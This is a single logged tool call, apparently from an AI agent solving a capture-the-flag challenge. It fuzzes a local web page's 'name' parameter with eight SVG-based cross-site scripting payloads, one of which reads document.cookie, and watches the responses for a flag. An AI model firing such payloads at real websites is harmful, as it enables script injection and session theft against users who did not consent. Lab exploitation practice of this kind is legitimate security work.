# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"keyword":"flag","max-body-size":700,"max-requests":8,"query":{"name":"{{params(p)}}"},"regexp":"Success|flag\\{","timeout":10,"url":"http://127.0.0.1:33087/page","variables":{"p":["\u003csvg onload=alert(\"XSS\")\u003e","\u003csvg onload=\"alert('XSS')\"\u003e","\u003csvg onload='alert(\"XSS\")'\u003e","\u003csvg onload=alert(String.fromCharCode(88,83,83))\u003e","\u003csvg onload=alert(document.cookie)\u003e","\u003csvg onerror=alert('XSS')\u003e","\u003csvg onload=alert('XSS')//\u003e","\u003csvg onload=alert('XSS') \u003e"]}},"identifier":"f4_quote_variants"}
```

